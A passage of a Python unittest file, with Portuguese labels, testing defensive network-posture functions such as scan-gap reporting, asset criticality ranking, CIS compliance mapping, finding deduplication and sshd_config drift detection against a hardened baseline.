            {"subnet": "192.168.2.0/24", "scanned_at": "2026-10-01"},
        ]
        result = netp.scan_schedule_gap_report(subnets, scans, reference_date="2026-12-06")
        gap_subnets = {gap["subnet"]: gap["status"] for gap in result["gaps"]}
        self.assertEqual(gap_subnets["10.0.0.0/24"], "nunca varrida")
        self.assertEqual(gap_subnets["192.168.2.0/24"], "desatualizada")
        self.assertNotIn("192.168.1.0/24", gap_subnets)
        with self.assertRaises(ValidationError):
            netp.scan_schedule_gap_report(subnets, scans, reference_date="invalida")

    def test_asset_criticality_rank(self):
        assets = [
            {"name": "db", "services": ["database"], "sensitive_data": True, "exposed": True},
            {"name": "pc", "services": ["ssh"], "sensitive_data": False, "exposed": False},
        ]
        result = netp.asset_criticality_rank(assets)
        self.assertEqual(result["ranked"][0]["name"], "db")
        self.assertEqual(result["ranked"][0]["level"], "critica")
        self.assertEqual(result["ranked"][1]["level"], "baixa")
        with self.assertRaises(ValidationError):
            netp.asset_criticality_rank("nao-lista")

    def test_network_evidence_bundle(self):
        findings = [{"key": "a", "severity": "alta"}, {"key": "b", "severity": "media"}]
        bundle = netp.network_evidence_bundle(findings, ["nmap", "sshd_config"])
        self.assertTrue(bundle["bundle_id"])
        self.assertEqual(bundle["counts"]["alta"], 1)
        self.assertEqual(bundle["sources"], ["nmap", "sshd_config"])
        with self.assertRaises(ValidationError):
            netp.network_evidence_bundle([{"key": "a"}], "nao-lista")

    def test_operator_network_report(self):
        findings = [{"key": "open_telnet", "severity": "alta"}]
        result = netp.operator_network_report(HOSTS, findings)
        self.assertIn("3 host(s)", result["summary"])
        self.assertEqual(len(result["top_findings"]), 1)
        self.assertTrue(result["recommendations"])
        clean = netp.operator_network_report([{"ip": "192.168.1.5", "ports": [], "services": []}], [])
        self.assertIn("Manter a rotina", clean["recommendations"][0])

    def test_network_timeline_build(self):
        events = [
            {"timestamp": "2026-12-06T12:00:00", "type": "scan", "host": "192.168.1.1", "detail": "varredura"},
            {"timestamp": "2026-12-06T09:00:00", "type": "login", "host": "192.168.1.10", "detail": "login ssh"},
            {"timestamp": "2026-12-06T09:30:00", "type": "login", "host": "192.168.1.10", "detail": "login ssh"},
        ]
        result = netp.network_timeline_build(events)
        self.assertEqual(result["timeline"][0]["type"], "login")
        self.assertEqual(result["by_type"]["login"], 2)
        self.assertEqual(len(result["gaps"]), 1)  # 09:30 -> 12:00
        with self.assertRaises(ValidationError):
            netp.network_timeline_build([{"timestamp": "invalido", "type": "x"}])

    def test_compliance_mapping_report(self):
        findings = [{"key": "open_telnet", "severity": "alta"}, {"key": "achado_novo", "severity": "media"}]
        result = netp.compliance_mapping_report(findings)
        self.assertEqual(result["mapped"][0]["cis"], "CIS 2.2.4")
        self.assertEqual(result["mapped"][1]["cis"], "CIS 3.3")
        self.assertEqual(result["uncovered_keys"], ["achado_novo"])

    def test_finding_dedup_report(self):
        findings = [
            {"host": "192.168.1.1", "check": "open_telnet", "port": 23, "severity": "alta"},
            {"host": "192.168.1.1", "check": "open_telnet", "port": 23, "severity": "alta"},
            {"host": "192.168.1.1", "check": "open_ftp", "port": 21, "severity": "media"},
        ]
        result = netp.finding_dedup_report(findings)
        self.assertEqual(result["total"], 2)
        self.assertEqual(result["duplicates_removed"], 1)

    def test_weekly_posture_digest(self):
        snapshots = [
            {"week": "2026-11-16", "hosts": 3, "open_ports": 10, "findings": 8, "score": 60},
            {"week": "2026-11-23", "hosts": 3, "open_ports": 8, "findings": 5, "score": 45},
            {"week": "2026-11-30", "hosts": 3, "open_ports": 6, "findings": 3, "score": 30},
        ]
        result = netp.weekly_posture_digest(snapshots)
        self.assertEqual(result["trend"], -30)
        self.assertEqual(result["trend_direction"], "melhorou")
        self.assertEqual(result["best_week"]["week"], "2026-11-30")
        self.assertEqual(result["average_score"], 45.0)
        with self.assertRaises(ValidationError):
            netp.weekly_posture_digest([])
        with self.assertRaises(ValidationError):
            netp.weekly_posture_digest([{"week": "invalida"}])

    def test_scan_result_archive_index(self):
        scans = [
            {"scan_id": "s1", "date": "2026-11-01", "subnet": "192.168.1.0/24", "hosts": 3, "findings": 5, "tool": "nmap"},
            {"scan_id": "s2", "date": "2026-12-01", "subnet": "192.168.1.0/24", "hosts": 4, "findings": 2, "tool": "nmap"},
            {"scan_id": "s3", "date": "2026-11-15", "subnet": "10.0.0.0/24", "hosts": 2, "findings": 1},
        ]
        result = netp.scan_result_archive_index(scans)
        self.assertEqual(result["index"][0]["scan_id"], "s2")
        self.assertEqual(len(result["by_subnet"]["192.168.1.0/24"]), 2)
        self.assertEqual(result["total"], 3)
        with self.assertRaises(ValidationError):
            netp.scan_result_archive_index([{"scan_id": "x", "date": "invalida"}])


# ---------------------------------------------------------------------------
# secure_config_cand_h1


BASELINE_SSHD = (
    "Port 22\nPermitRootLogin no\nPasswordAuthentication no\n"
    "PubkeyAuthentication yes\nPermitEmptyPasswords no\nMaxAuthTries 3\n"
)


class SecureConfigTest(unittest.TestCase):
    def test_sshd_config_drift_regression(self):
        current = BASELINE_SSHD.replace("PermitRootLogin no", "PermitRootLogin yes")
        result = scfg.sshd_config_drift_report(current, BASELINE_SSHD)
        self.assertTrue(result["drift"])
        self.assertEqual(result["counts"]["regressao"], 1)
        change = result["changes"][0]
        self.assertEqual(change["key"], "permitrootlogin")
        self.assertEqual(change["old_value"], "no")
        self.assertEqual(change["new_value"], "yes")
        self.assertEqual(result["findings"][0]["severity"], "alta")

    def test_sshd_config_drift_improvement(self):
        baseline = BASELINE_SSHD.replace("PasswordAuthentication no", "PasswordAuthentication yes")
        result = scfg.sshd_config_drift_report(BASELINE_SSHD, baseline)
        self.assertEqual(result["counts"]["melhoria"], 1)
        self.assertEqual(result["findings"][0]["severity"], "info")

    def test_sshd_config_drift_new_and_removed(self):
        current = BASELINE_SSHD + "X11Forwarding no\n"
        result = scfg.sshd_config_drift_report(current, BASELINE_SSHD)
        self.assertEqual(result["counts"]["nova"], 1)
        removed = scfg.sshd_config_drift_report(BASELINE_SSHD.replace("MaxAuthTries 3\n", ""), BASELINE_SSHD)
        self.assertEqual(removed["counts"]["removida"], 1)

    def test_sshd_config_drift_no_change(self):
        result = scfg.sshd_config_drift_report(BASELINE_SSHD, BASELINE_SSHD)
        self.assertFalse(result["drift"])
        self.assertEqual(result["total_changes"], 0)

    def test_sshd_config_drift_numeric(self):
        current = BASELINE_SSHD.replace("MaxAuthTries 3", "MaxAuthTries 10")
        result = scfg.sshd_config_drift_report(current, BASELINE_SSHD)
        self.assertEqual(result["counts"]["regressao"], 1)
        tighter = BASELINE_SSHD.replace("MaxAuthTries 3", "MaxAuthTries 2")
        result2 = scfg.sshd_config_drift_report(tighter, BASELINE_SSHD)
        self.assertEqual(result2["counts"]["melhoria"], 1)

    def test_sshd_config_drift_bad_input(self):
        with self.assertRaises(ValidationError):
            scfg.sshd_config_drift_report(123, BASELINE_SSHD)
        with self.assertRaises(ValidationError):
            scfg.sshd_config_drift_report(BASELINE_SSHD, None)


if __name__ == "__main__":
    unittest.main()
